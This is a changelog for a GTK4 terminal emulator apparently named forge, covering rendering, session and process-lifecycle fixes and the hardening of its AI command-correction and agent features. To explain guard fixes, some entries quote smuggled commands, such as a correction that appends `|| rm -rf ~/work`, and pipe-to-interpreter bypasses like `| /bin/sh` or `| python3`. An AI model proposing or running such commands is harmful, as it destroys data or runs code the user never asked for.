- 在提示符下按 Tab 弹出的补全菜单不再被压在只有六行高的 live 卡片里。prompt 状态下 live
  网格此前被钉在卡片自己的 `MIN_INPUT_ROWS` 高度上，而子进程通过 `pty_grid_size` 拿到的却
  是整个视口的 winsize：jsh 按视口一半排布的菜单撞进一个六行的终端，大部分直接滚进 live
  VTE 的 scrollback，只剩四行躲在浮层滚动条后面，下面整片 pane 是空的。现在提示符拿到和
  运行中命令相同的整视口网格，而**卡片**按 shell 实际画出的行数测量——菜单打开时长高覆盖
  它，菜单关闭后收回到紧凑输入行。jsh 的 AI 解释、签名提示，以及任何两行提示符同样受益。
  开启 `preserve_live_scrollback` 的 pane 提示符落在 ring 底部而不是被清空屏幕的顶部，因此
  仍按原来的方式把网格钉在卡片上。
- AI 命令纠错的三个护栏补齐，与 anvil/ember/frost 对齐：候选命令的控制语法检查此前逐个匹配单字符标记，而 `"&&"` 本身包含 `"&"`，因此无法区分 `a & b` 与 `a && b`——原命令里已经有 `|` 时，`ls | grep foo || rm -rf ~/work` 会被当成 `ls | grep foo` 的合法纠正接受；现在改为比较标记集合（`&&`、`||`、`;`、`|`、`&`、`>`、`<`、`$(`、反引号），只复用原命令已有算子的候选仍然放行。远程执行护栏补上 `mosh`（与 `ssh` 一样会在用户没有输入过的主机上开交互会话）。失败分类器改用共享的 `jterm_core::review_input::validate`，不再自己扫描空串与控制符：带 U+202E 等视觉欺骗字符的命令此前会被分类、进入发往 provider 的纠错 prompt，并显示在审阅卡片的“原命令”栏；16 KiB 命令长度上限保持不变。分类覆盖同时补齐：退出码 127（POSIX 的 command not found）在 shell 措辞无法识别时回退到命令的第一个可执行词，`no such subcommand` 加入未知子命令措辞表。
- 窗口快照中无法解析的 `ai_conversation=` 行不再静默丢弃整个会话库：“没有这一行”与“有这一行但本版本读不了”此前是同一个返回值，而窗口早已把快照重命名到自己的 `.active` 文件上，紧接着的第一次自动保存就会用不含该行的内容覆盖它——重复行、超长行、损坏行，以及由更新版本 forge 按更新 schema 写下的会话库，都会被永久删除。现在这种行会先把快照文件隔离到一旁（与读取失败的快照同样处理）再继续，标签页恢复不受影响（它读的是已经在内存里的内容）。
- Block 模式下"每输入一条命令，整个 block 先占满全屏、一闪而过再恢复"的闪屏已修复。
  live cell 的高度此前由**状态**决定而不是由内容决定：`CommandStart` 一到就从 ~6 行的
  prompt 直接跳到整个视口，并一直保持到下一个 prompt —— follow-bottom 把所有已完成块顶
  出屏幕，而最终替换它的卡片只有输出那么高，于是每条命令周围都套着一次"整页空白出现再
  塌陷"的闪烁，哪怕这条命令只打印一行。现在 live 卡片跟着**已经产生的输出**长高
  （`max(MIN_INPUT_ROWS, 已写入行数)`，以视口封顶），也就是 ember / frost 一直在用的规则：
  历史留在屏幕上，输出流进来时一行一行地向上平移。

  底下的终端没有变：运行中的命令仍然通过 `vte.set_size` 拿到整个视口的网格——那正是
  `pty_grid_size` 告诉子进程的 winsize，也是任何按绝对行号重绘的程序（`top`、`watch`、
  裸 `clear`）需要的行数。变短的只有**卡片**，靠一层 clip 实现：`gtk4::Fixed` 放在一个
  不参与测量、`Overflow::Hidden` 的 overlay 里，终端拿到自己请求的完整高度，而卡片只测量
  一个占位 Box。GTK 是从分配尺寸推导 VTE 网格的，所以别的控件都做不到这件事——
  ScrolledWindow/Viewport 和普通的非 FILL overlay 子控件实测都会把网格压到可见高度。

  行数从 live 终端本身读出（屏幕顶端到光标），并按命令锁存一个高水位，因此 `\r` 进度条
  或 `ESC[1A` 重绘不会让卡片缩到已经显示的输出之下。命令若清掉了 scrollback（`ESC[3J`），
  VTE 的 adjustment 与光标会落在两套坐标里，这种情况会被识别出来并退回原来的整页卡片，
  而不是冒着藏住输出的风险。`preserve_live_scrollback = true` 时同样退回整页。
- Block 模式下概率性出现的“输入时什么都不显示、按下回车后整行命令才一次性出现并正常执行”已修复。
  `OSC 133;B` 之后 forge 会短暂拦下 PTY 字节（feed fence），让 prompt 光标锚点先稳定下来再回放，
  这个拦截的唯一所有者是锚点稳定回调。此前该回调在**放弃**稳定时（用户已经在编辑、有待提交输入、
  上一条命令留下 typeahead，或光标在安全期限内始终没稳定）只回放当时已拦下的字节就结束，却把
  `prompt_anchor_ready` 留在 false —— 于是同一个 prompt 后续每一段字节（正是 shell 对用户按键的回显）
  继续被拦下，而下一次真正的排空要等到 `CommandStart`，也就是回车之后。最容易复现的是命令运行期间
  先打字（typeahead）：下一个 prompt 一打开就是 dirty 的，稳定回调第一帧即放弃，该 prompt 的输入
  全程不可见。现在放弃与超时路径都会显式释放 fence，其后的字节直接进入 live VTE；被更新的 PromptEnd
  取代的回调则完全不碰环形缓冲与标志（那属于新的 prompt）。锚点丢失时的命令捕获行为不变——它本来
  就已按 `prompt_anchor_ready` 回落到输入影子文本。

- 关闭 pane / 标签页 / 窗口时的四个子进程缺陷（PID 复用与僵尸）一并消除，均由共享的 `ChildLifecycle` 在类型上保证：**其一**，终止不再先对裸 pid 发信号、事后才读 `/proc` 判断要不要打进程组——句柄是内核绑定的，pid 被复用时信号直接 `ESRCH` 失败，负 pid 的进程组信号也改为先验证组长身份再发，此前那句"防 PID 复用"的注释与实现并不相符。**其二**，升级线程不再靠 `kill(pid, 0)` 判断存活——它与唯一的回收者之间没有任何同步，僵尸和已被复用的 pid 都会被判为"还活着"并继续升级；现在每一级信号都与 `waitpid` 在同一把锁下串行，状态一经观测即拒绝再发信号。**其三**，`fork` 成功但随后 `master.try_clone`、PTY 输入 worker 或读线程创建失败时（例如 fd 耗尽），子进程此前只被信号处理、从不 `waitpid`，会留下与进程同寿的僵尸；这些路径现在统一 kill 后同步回收。**其四**，显式关闭 pane 后紧跟着 widget drop 会对同一个 pid 起两条升级线程（第二条在第一条回收之后仍在发信号），现在第二次终止请求会发现已有终止在进行中并直接返回。新增测试覆盖失败 spawn 路径不留僵尸、以及"显式关闭 + drop"只跑一条升级阶梯并完成回收。

- Block 模式的动态颜色查询（OSC 10/11/12 `?`）不再返回过期的主题色：应用通过 OSC 10/11/12 设置前景/背景/光标色后（主题切换工具、vim `background=` 探测等；原始字节仍照常透传，live VTE 原生变色），共享解析器现在发出 `ColorSet`/`ColorReset` 事件，每个 pane 据此跟踪动态覆盖值——支持 `#RRGGBB` 十六进制、X11 `rgb:R/G/B`（每通道 1–4 位十六进制，按 XParseColor 语义缩放）与颜色名，无法解析的值忽略——后续查询以既有的 `rgb:RRRR/GGGG/BBBB` 格式回答动态值，OSC 110/111/112 复位后回落到主题色。动态前景/背景生效期间新完成的 Block 快照 VTE 也叠加同一覆盖色，不再与已变色的 live 视图形成明显割裂。

### Security

- workflow 加载的两处薄弱点随迁移关闭，两处都只在 forge 存在：命令模板此前只检查长度和 `review_input::validate`，从不做 `contains_visual_spoofing`（只有 name、description、tags 做），带 bidi 覆盖或默认忽略字符的命令因此可以加载并预填进审阅编辑行；现在与其他字段同规则，任何一项不合格就拒绝整份文件。用户目录此前由 `HOME` 推导并 `unwrap_or_default()`，`HOME` 未设置时 forge 会去扫 `./.config/forge/workflows`——克隆一个含该目录的仓库、在其中启动 forge，仓库里的文件就成了优先级最高的 workflow 层；现在改用 `glib::user_config_dir()`，任何非绝对路径的答案都视为查不到并跳过该层，绝不相对进程 CWD 解析。符号链接的 workflow 文件继续由 `O_NOFOLLOW` 拒绝（forge 原本就是如此，家族其余成员现在与之一致）。

- 命令纠错的三个安全漏洞随迁移一并关闭（每个都只在部分副本中存在，因此合并本身就是修复动作）：

  - **不再自动执行第三方用户拥有的 helper 程序。** `host.rs` 的判据是 `mode & 0o022 != 0 || (uid == euid && mode & 0o200 != 0)`，一个属于另一个账户、权限 0755 的可执行文件对它回答“我写不了”，而 helper 解析会扫描用户自己的 `PATH`——在共享构建机上，排在 `/usr/bin` 之前的恶意 `bash` 会被任何一条失败命令自动拉起，无需提示、无需用户操作。给子进程钳制 `PATH`（forge 一直在做，钳到 `/usr/bin:/bin`）解决不了这个问题：helper 本身就是那个恶意程序。现在统一使用 `jterm_core::helper` 的判据（拒绝 `owner != 0 && owner != euid`）。代价是：如果一台机器上唯一可用的 helper 恰好属于第三方用户，该机器上的 PATH / APT 证据会直接消失，纠错退化为无本地证据可用。
  - **root 下重新可用。** 同一个表达式在 euid 0 时反向成立（每个 root 拥有的二进制都满足 `uid == euid`），因此容器里或 `sudo forge` 启动的 forge 此前拒绝所有系统 helper，静默地不再产出任何 APT / PATH 验证过的纠正。现在恢复正常。
  - **候选命令不能再新增“管道进解释器”。** 标记超集检查只判断某个标记是否*存在*，所以当原命令已经含有管道时，追加 `| sh` 不引入新标记，可以完整通过。forge 是四份副本里唯一做了检查的，但只匹配四种字面写法，`|  sh`（两个空格）、`| /bin/sh`、`| zsh`、`| python3` 都能绕过。新规则拆分管道并比较各阶段实际调用的解释器集合，并有一条以 jagent 自身词法器为基准的测试防止家族分叉。`ls | gerp foo` → `ls | grep foo` 仍然照常提供。

  同时：cwd 中的 bidi 覆盖字符现在以 U+FFFD 形式到达 provider，而不是原样的欺骗序列（`serde_json` 会转义 C0 控制符，但会原样放行 bidi 覆盖与默认忽略字符）；约 1 MiB 的 provider 应答在交给 `serde_json` 之前就被拒绝，不会在纠错 worker 线程上解析；来自终端输出的约 8 KiB 攻击者可控错误 token 不再进入卡片文案；超过 16 KiB 的命令行仍然静默拒绝（forge 原本就是如此，另外三个终端现在与之一致）。持有 stdout 的后台探测子孙进程不再能永久挂住 `forge-command-correction` worker：只有确实向进程组发过信号时才 join 读取线程，否则分离。

- 删除会以写令牌执行 PR 分支脚本的一次性 `pull_request_target` 迁移工作流；新增已知个人
  地址/路径隐私护栏、完整 `cargo deny` 依赖策略和独立 Xvfb GTK 回归 job。维护脚本的
  `bash -n` / ShellCheck 现在动态覆盖 `scripts/` 与 `packaging/` 下的全部 shell 文件，
  调试脚本默认只显示会话元数据，查看原始内容必须显式 opt-in。

- 会话恢复回放加固（移植 anvil 的同类修复）：可恢复命令此前以空格拼接成字符串保存、恢复时按 `", "` 拆分后原样写入 PTY——远端参数里的 `;`、逗号或换行可以在重启后被拆成一条新的本地命令。现在窗口快照保存结构化 argv（JSON 数组），回放前用配置 shell 对应的语法（POSIX 单引号或 PowerShell `& '...'`）把整个 argv 安全引用为恰好一条命令；含控制字符的 argv 或未知 shell 语法一律跳过回放并记录警告。旧快照里拼接字符串形式的命令仍可正常加载（标签页、目录、会话 ID 不受影响），但绝不自动回放，丢弃时记 debug 日志。
- AI credential contents remain outside `config.toml`: environment variables take priority, with an optional owner-only `ai_api_key_file` fallback; safe mode disables AI/Agent, executable notebooks, history, remote hosts, restoration, and persistence.
- AI chat metadata, completed pairs, drafts, and provider-bound Block context share the bounded, owner-only, atomically replaced per-window snapshot. Redaction covers active, non-active, and archived chats, and in-flight requests are never restored as completed replies.
- AI/Agent command proposals never submit or execute a command without an explicit user action.
- Agent approval is refused while the bound Block prompt is busy or already contains input; malformed model output never degrades into a runnable proposal.
- Agent proposals and edits must be one visible line with no control characters; recognized privilege, destructive filesystem/system/container, and forced-Git operations require a second exact-command confirmation.
- Selected Block command/output/cwd bytes are bounded, JSON-escaped and sent as explicitly untrusted user-role data instead of being interpolated into the system prompt.
- History, workflow, file-tree and AI review insertions reject line breaks and terminal control characters before writing to a PTY.
- Support archives are created owner-only, make no network requests, and exclude configuration/history/session contents, credentials, host identity, SSH targets, and local paths.
- The repository is dual-licensed under `MIT OR Apache-2.0`; crates.io publication remains separately disabled with `publish = false`.

## [0.2.0] - 2026-07-14

### Added

- Modern GTK4 `TreeListModel`/`ListView` file browser with asynchronous lazy directory scans.
- Per-window session snapshots with atomic claiming, stale-process recovery, legacy migration, retention, and doctor counts.
- Target-aware logging with relative timestamps and module filters.
- Cargo-or-Nix installation, safe uninstall, project governance documentation, Dependabot, and RustSec auditing.

### Changed

- Session snapshots and Block history use owner-only Unix permissions and durable atomic replacement.
- CI validates maintained shell scripts and preserves complete formatting diagnostics.
- Temporary source-export migration workflows and marker files were removed after publication.

### Security

- Persisted commands, output, working directories, and session metadata are restricted to `0700` directories and `0600` files on Unix.
